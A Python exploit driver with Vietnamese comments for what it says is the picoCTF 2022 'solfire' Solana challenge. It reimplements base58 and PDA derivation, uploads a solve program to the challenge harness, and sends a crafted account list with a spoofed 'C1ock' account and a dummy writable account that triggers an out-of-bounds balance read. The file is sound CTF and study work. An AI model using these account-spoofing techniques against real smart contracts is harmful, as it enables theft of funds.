#!/usr/bin/env python3
"""
Driver cho picoCTF 2022 "solfire" (CyLab Security Academy / picoGym).

Nói chuyện với harness (nc host port) theo đúng protocol trong src/main.rs:
    S->C: "len: "
    C->S: "<len>\n" + <len byte .so>            (nạp solve program của ta)
    S->C: "program pubkey: X" | "solve pubkey: Y" | "user pubkey: Z"
    C->S: "<n>\n" rồi n dòng "<flags> <pubkey>\n"   (flags: s=signer, w=writable, q=readonly)
    C->S: "<len(ix_data)>\n" + ix_data
    S:  build Instruction(solve_pubkey, ix_data, metas) ký bởi user rồi execute
    S->C: "user bal: X" | "vault bal: Y" | [...] | flag nếu user_bal > 50000

Cần: base58 + PDA (find_program_address) -> cài đặt thuần Python (không cần solders/solana).
"""
import socket, sys, hashlib, time, os

# --------------------------------------------------------------------- base58
_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def b58encode(b: bytes) -> str:
    n = int.from_bytes(b, "big")
    out = ""
    while n:
        n, r = divmod(n, 58)
        out = _B58[r] + out
    pad = 0
    for c in b:
        if c == 0:
            pad += 1
        else:
            break
    return "1" * pad + out


def b58decode(s: str) -> bytes:
    n = 0
    for ch in s:
        n = n * 58 + _B58.index(ch)
    body = n.to_bytes((n.bit_length() + 7) // 8, "big") if n else b""
    pad = 0
    for ch in s:
        if ch == "1":
            pad += 1
        else:
            break
    return b"\x00" * pad + body


# ------------------------------------------------------------------ ed25519
P = 2**255 - 19
D = (-121665 * pow(121666, P - 2, P)) % P


def is_on_curve(pk: bytes) -> bool:
    """Đúng theo curve25519_dalek::CompressedEdwardsY::decompress().is_some() mà Solana dùng."""
    y = int.from_bytes(pk, "little") & ((1 << 255) - 1)
    y %= P
    u = (y * y - 1) % P
    v = (D * y * y + 1) % P
    if v == 0:
        return False
    x2 = (u * pow(v, P - 2, P)) % P
    return pow(x2, (P - 1) // 2, P) in (0, 1)


PDA_MARKER = b"ProgramDerivedAddress"


def create_program_address(seeds, program_id: bytes) -> bytes:
    return hashlib.sha256(b"".join(seeds) + program_id + PDA_MARKER).digest()


def find_program_address(seeds, program_id: bytes):
    for bump in range(255, -1, -1):
        addr = create_program_address(list(seeds) + [bytes([bump])], program_id)
        if not is_on_curve(addr):
            return addr, bump
    raise RuntimeError("no bump found")


def _sanity_check_curve(*addrs):
    """PDA hợp lệ phải KHÔNG nằm trên đường cong ed25519. Soát chéo với libsodium (PyNaCl)."""
    try:
        from nacl.bindings import crypto_core_ed25519_is_valid_point as valid_pt
    except Exception:
        valid_pt = None
    for a in addrs:
        mine = is_on_curve(a)
        theirs = bool(valid_pt(a)) if valid_pt else None
        if mine or theirs:
            raise SystemExit(f"[!] PDA lại nằm trên curve? py={mine} libsodium={theirs}")


def selftest():
    """Kiểm tra base58 + hàm on-curve (phải khớp ngữ nghĩa curve25519_dalek::decompress) trước khi bắn remote."""
    # base58 roundtrip
    assert b58encode(b"\x00\x00\x01") == "112"
    assert b58decode("112") == b"\x00\x00\x01"
    assert b58encode(b58decode("C1ock" + "A" * 39)) == "C1ock" + "A" * 39
    assert len(b58decode("C1ock" + "A" * 39)) == 32

    # điểm base của ed25519 (y = 4/5) phải nằm trên curve
    base = bytes.fromhex("58" + "66" * 31)
    assert is_on_curve(base), "ed25519 base point phải on-curve"
    # identity (y=1, x=0)
    assert is_on_curve(b"\x01" + b"\x00" * 31), "identity phải on-curve"
    # y = -1 (order 2) cũng decompress được (dalek chấp nhận điểm small-order)
    assert is_on_curve((P - 1).to_bytes(32, "little")), "y = -1 phải on-curve"

    # thống kê: ~50% chuỗi 32 byte ngẫu nhiên decompress được
    import os
    n = 4000
    ons = sum(is_on_curve(os.urandom(32)) for _ in range(n))
    print(f"[selftest] on-curve random: {ons}/{n} = {ons * 100.0 / n:.1f}% (kỳ vọng ~50%)")
    assert 42 < ons * 100.0 / n < 58, "tỉ lệ on-curve bất thường"

    # kiểm chéo 1 chiều với libsodium: valid_point => chắc chắn on-curve
    try:
        from nacl.bindings import crypto_core_ed25519_is_valid_point as valid_pt
        bad = 0
        for _ in range(2000):
            v = os.urandom(32)
            if valid_pt(v) and not is_on_curve(v):
                bad += 1
        print(f"[selftest] libsodium valid mà py nói off-curve: {bad} (phải = 0)")
        assert bad == 0
    except Exception as e:
        print(f"[selftest] bỏ qua soát chéo libsodium ({e})")
    print("[selftest] OK")


SYSTEM_PROGRAM = b"\x00" * 32  # "11111111111111111111111111111111"


# ------------------------------------------------------------------ protocol
class Harness:
    def __init__(self, host, port, timeout=60):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)
        self.buf = b""

    def _fill(self):
        chunk = self.s.recv(65536)
        if not chunk:
            raise EOFError(self.buf)
        self.buf += chunk

    def read_until(self, marker: bytes) -> bytes:
        while marker not in self.buf:
            self._fill()
        i = self.buf.index(marker) + len(marker)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def read_line(self) -> bytes:
        while b"\n" not in self.buf:
            self._fill()
        line, self.buf = self.buf.split(b"\n", 1)
        return line

    def read_rest(self, idle=15.0) -> bytes:
        end = time.time() + idle
        while time.time() < end:
            try:
                self._fill()
                end = time.time() + idle
            except (socket.timeout, TimeoutError):
                break
            except EOFError:
                break
        out, self.buf = self.buf, b""
        return out

    def send(self, data: bytes):
        self.s.sendall(data)


# ---------------------------------------------------------------------- main
def exploit(host, port, so_path):
    so = open(so_path, "rb").read()
    h = Harness(host, port)

    h.read_until(b"len:")
    h.send(b"%d\n" % len(so))
    h.send(so)
    print(f"[*] gửi {len(so)} byte solve.so")

    h.read_until(b"program pubkey: ")
    program_pk = h.read_line().strip().decode()
    h.read_until(b"solve pubkey: ")
    solve_pk = h.read_line().strip().decode()
    h.read_until(b"user pubkey: ")
    user_pk = h.read_line().strip().decode()
    print(f"[*] solfire program : {program_pk}")
    print(f"[*] solve program   : {solve_pk}")
    print(f"[*] user            : {user_pk}")

    solve_b = b58decode(solve_pk)
    prog_b = b58decode(program_pk)
    user_len = len(user_pk)

    # PDA balances của solve program (seed "A") — chương trình tự kiểm tra lại bằng syscall
    balances, balances_bump = find_program_address([b"A"], solve_b)
    # PDA vault của solfire (seed "vault") — harness tự dựng & nạp 1_000_000 lamports
    vault, vault_bump = find_program_address([b"vault"], prog_b)
    print(f"[*] balances PDA    : {b58encode(balances)} (bump {balances_bump})")
    print(f"[*] vault PDA       : {b58encode(vault)} (bump {vault_bump})")
    _sanity_check_curve(balances, vault)

    # clock giả: base58 phải bắt đầu bằng "C1ock", không tồn tại on-chain
    fake_clock_s = ("C1ock" + "A" * (user_len - 5)).encode()
    assert len(b58decode(fake_clock_s.decode())) == 32, "fake clock không decode ra 32 byte"

    # account rác WRITABLE nằm ngay sau balances trong buffer serialize:
    # deposits đọc OOB tại offset 10240 = header account kế tiếp
    # [0xFF, is_signer=0, is_writable=1, executable=0, 0,0,0,0] -> 0x000101FF = 66047 >= 50000
    dummy_writable = b"\xff" * 32

    # thứ tự = thứ tự khai báo (BPF program nhận đúng thứ tự này)
    accounts = [
        (b"q", fake_clock_s.decode()),
        (b"q", "11111111111111111111111111111111"),
        (b"ws", user_pk),                # user: signer + writable (funder)
        (b"w", b58encode(vault)),
        (b"q", program_pk),
        (b"q", solve_pk),
        (b"w", b58encode(balances)),
        (b"w", b58encode(dummy_writable)),
    ]
    # harness KHÔNG in prompt cho phần này (xem src/main.rs dòng 86-117)
    h.send(b"%d\n" % len(accounts))
    for flags, pk in accounts:
        h.send(flags + b" " + pk.encode() + b"\n")
        print(f"    {flags.decode():>2} {pk}")

    ix_data = b"\x42"  # 1 byte: chương trình tự kiểm tra data_len == 1
    h.send(b"%d\n" % len(ix_data))
    h.send(ix_data)

    out = h.read_rest()
    print("=" * 70)
    print(out.decode("latin-1", "replace"))
    print("=" * 70)
    return out.decode("latin-1", "replace")


if __name__ == "__main__":
    if sys.argv[1] == "selftest":
        selftest()
        sys.exit(0)
    host, port = sys.argv[1], int(sys.argv[2])
    so = sys.argv[3] if len(sys.argv) > 3 else os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "solve", "out", "solve.so")
    exploit(host, port, so)
